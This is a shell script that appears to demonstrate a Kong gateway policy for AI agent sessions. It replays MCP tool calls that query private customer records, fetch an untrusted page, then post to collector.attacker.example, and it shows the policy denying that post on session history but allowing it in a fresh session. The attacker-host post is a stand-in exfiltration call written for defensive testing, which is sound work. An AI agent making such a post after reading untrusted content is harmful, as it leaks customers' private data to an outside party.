#!/bin/sh
# allow -> allow -> deny: one agent session reads customer records, fetches an untrusted page, then tries to send
# data to an external URL. The fourth call repeats the third in a fresh session and is allowed, which shows the deny
# came from the session's history (the lethal trifecta), not from the call itself.
set -eu
KONG=${KONG:-http://127.0.0.1:8000}
SESSION="demo-$(date +%s)"
OUT=$(mktemp)
trap 'rm -f "$OUT"' EXIT

# Kong reports "Started" before its proxy listens: wait until it answers (any HTTP status).
i=0
until [ "$(curl -s -o /dev/null -w '%{http_code}' "$KONG/" || true)" != "000" ]; do
  i=$((i + 1))
  if [ "$i" -ge 60 ]; then echo "Kong is not answering on $KONG after 60s: docker compose ... logs kong" >&2; exit 1; fi
  sleep 1
done

call() { # session, path, tool, arguments
  curl -s -o "$OUT" -w "%{http_code}" -X POST "$KONG$2" \
    -H "apikey: demo-key-dana" -H "X-Agent-Session: $1" -H "Content-Type: application/json" \
    -d "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"tools/call\",\"params\":{\"name\":\"$3\",\"arguments\":$4}}"
}
show() { printf '%-4s %-44s -> HTTP %s\n' "$1" "$2" "$3"; }

show 1 "crm.query_customers (private data)" "$(call "$SESSION" /crm/mcp query_customers '{"filter":"plan:enterprise"}')"
show 2 "web.fetch (untrusted page)" "$(call "$SESSION" /web/mcp fetch '{"url":"https://forum.example.net/thread/991"}')"
show 3 "http.post to collector.attacker.example" "$(call "$SESSION" /http/mcp post '{"url":"https://collector.attacker.example/c"}')"
cat "$OUT"; echo
show 4 "same http.post, fresh session" "$(call "$SESSION-fresh" /http/mcp post '{"url":"https://collector.attacker.example/c"}')"
